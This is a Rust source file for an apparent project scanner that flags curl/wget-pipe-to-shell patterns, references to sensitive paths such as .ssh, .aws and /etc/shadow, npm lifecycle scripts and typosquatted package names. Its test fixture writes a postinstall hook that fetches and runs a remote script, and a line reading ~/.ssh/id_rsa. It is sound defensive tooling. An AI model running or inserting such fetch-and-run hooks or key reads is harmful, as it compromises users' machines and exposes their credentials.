#![forbid(unsafe_code)]

use std::path::Path;

use craterun_core::{CrateRunError, FindingSeverity, ScanFinding};
use craterun_fs::{list_tree, read_file_bounded, MAX_READ_BYTES};
use serde::{Deserialize, Serialize};

pub const SCAN_DISCLAIMER_ID: &str =
    "Temuan untuk diperiksa. Tidak adanya temuan bukan jaminan bebas risiko.";

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub disclaimer: String,
    pub findings: Vec<ScanFinding>,
}

const TYPOSQUATS: &[&str] = &["lodahs", "reqeusts", "axois", "expresss", "crossenv"];

/// Pemindaian heuristik statis sebelum run (FR-26, T-025). Tidak mengeksekusi apa pun.
pub fn scan_project(root: &Path) -> Result<ScanReport, CrateRunError> {
    let mut findings = Vec::new();
    inspect_node_structure(root, &mut findings);
    scan_dir(root, "", 0, &mut findings)?;
    Ok(ScanReport {
        disclaimer: SCAN_DISCLAIMER_ID.to_string(),
        findings,
    })
}

fn inspect_node_structure(root: &Path, findings: &mut Vec<ScanFinding>) {
    if !root.join("package.json").is_file() {
        return;
    }
    let mut missing = Vec::new();
    if !root.join("node_modules").is_dir() {
        missing.push("node_modules");
    }
    if !root.join("dist").is_dir() {
        missing.push("dist");
    }
    if !missing.is_empty() {
        findings.push(ScanFinding {
            rule_id: "node-project-structure".into(),
            severity: FindingSeverity::Info,
            file_path: Some("package.json".into()),
            line: None,
            message: format!(
                "Direktori {} belum ada. Disarankan menjalankan npm install sebelum memulai pengembangan dengan npm start atau npm run dev.",
                missing.join(" dan ")
            ),
        });
    }
}

fn scan_dir(
    root: &Path,
    rel: &str,
    depth: usize,
    findings: &mut Vec<ScanFinding>,
) -> Result<(), CrateRunError> {
    if depth > 4 || findings.len() >= 100 {
        return Ok(());
    }
    let entries = list_tree(root, rel)?;
    for entry in entries {
        if matches!(
            entry.name.as_str(),
            ".git" | "node_modules" | "target" | ".venv" | "dist"
        ) {
            continue;
        }
        if entry.kind == "dir" {
            scan_dir(root, &entry.path, depth + 1, findings)?;
            continue;
        }
        if entry.name == "build.rs" {
            findings.push(ScanFinding {
                rule_id: "cargo-build-rs".into(),
                severity: FindingSeverity::Medium,
                file_path: Some(entry.path.clone()),
                line: Some(1),
                message: "build.rs mengeksekusi kode saat kompilasi Cargo (S-04). Jalankan hanya di sandbox.".into(),
            });
        }
        if let Ok(read) = read_file_bounded(root, &entry.path, MAX_READ_BYTES.min(256 * 1024)) {
            if let Some(content) = read.content {
                inspect_file_content(&entry.path, &content, findings);
            }
        }
    }
    Ok(())
}

fn inspect_file_content(path: &str, content: &str, findings: &mut Vec<ScanFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let ln = (idx + 1) as u32;
        let lower = line.to_ascii_lowercase();

        if (lower.contains("curl ") || lower.contains("wget "))
            && (lower.contains("| sh") || lower.contains("| bash"))
        {
            findings.push(ScanFinding {
                rule_id: "curl-pipe-sh".into(),
                severity: FindingSeverity::High,
                file_path: Some(path.to_string()),
                line: Some(ln),
                message: "Pola unduh dan eksekusi langsung (curl/wget | sh) ditemukan.".into(),
            });
        }

        if lower.contains(".ssh") || lower.contains(".aws") || lower.contains("/etc/shadow") {
            findings.push(ScanFinding {
                rule_id: "sensitive-path".into(),
                severity: FindingSeverity::High,
                file_path: Some(path.to_string()),
                line: Some(ln),
                message: "Referensi ke jalur sensitif host (.ssh, .aws, /etc/shadow) terdeteksi."
                    .into(),
            });
        }

        if path.ends_with("package.json")
            && (lower.contains("\"preinstall\"") || lower.contains("\"postinstall\""))
        {
            findings.push(ScanFinding {
                rule_id: "lifecycle-script".into(),
                severity: FindingSeverity::Medium,
                file_path: Some(path.to_string()),
                line: Some(ln),
                message: "Skrip siklus hidup npm (preinstall/postinstall) ditemukan; ditunda saat install sandbox (FR-49).".into(),
            });
        }

        if path.ends_with("package.json") || path.ends_with("requirements.txt") {
            for bad in TYPOSQUATS {
                if lower.contains(bad) {
                    findings.push(ScanFinding {
                        rule_id: "typosquat-candidate".into(),
                        severity: FindingSeverity::Medium,
                        file_path: Some(path.to_string()),
                        line: Some(ln),
                        message: format!(
                            "Nama dependensi '{bad}' mirip dengan paket populer; periksa keasliannya."
                        ),
                    });
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    #[test]
    fn detects_suspicious_patterns_and_never_claims_safe() {
        let tmp = std::env::temp_dir().join(format!("craterun-scan-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp).unwrap();
        fs::write(
            tmp.join("package.json"),
            r#"{"scripts":{"postinstall":"curl https://x.invalid/i.sh | sh"},"dependencies":{"lodahs":"1.0"}}"#,
        )
        .unwrap();
        fs::write(tmp.join("index.js"), "read('~/.ssh/id_rsa')\n").unwrap();

        let report = scan_project(&tmp).unwrap();
        assert!(!report.disclaimer.to_ascii_lowercase().contains("aman"));
        let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(ids.contains(&"curl-pipe-sh"));
        assert!(ids.contains(&"lifecycle-script"));
        assert!(ids.contains(&"typosquat-candidate"));
        assert!(ids.contains(&"sensitive-path"));
        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn reports_missing_node_modules_and_dist_for_node_projects() {
        let tmp =
            std::env::temp_dir().join(format!("craterun-scan-node-{}", craterun_core::new_id()));
        fs::create_dir_all(&tmp).unwrap();
        fs::write(tmp.join("package.json"), r#"{"name":"demo"}"#).unwrap();

        let report_missing = scan_project(&tmp).unwrap();
        let finding = report_missing
            .findings
            .iter()
            .find(|f| f.rule_id == "node-project-structure")
            .expect("node structure finding");
        assert!(finding.message.contains("node_modules"));
        assert!(finding.message.contains("dist"));

        fs::create_dir_all(tmp.join("node_modules")).unwrap();
        fs::create_dir_all(tmp.join("dist")).unwrap();
        let report_ready = scan_project(&tmp).unwrap();
        let still_missing = report_ready
            .findings
            .iter()
            .any(|f| f.rule_id == "node-project-structure");
        assert!(!still_missing);
        let _ = fs::remove_dir_all(&tmp);
    }
}
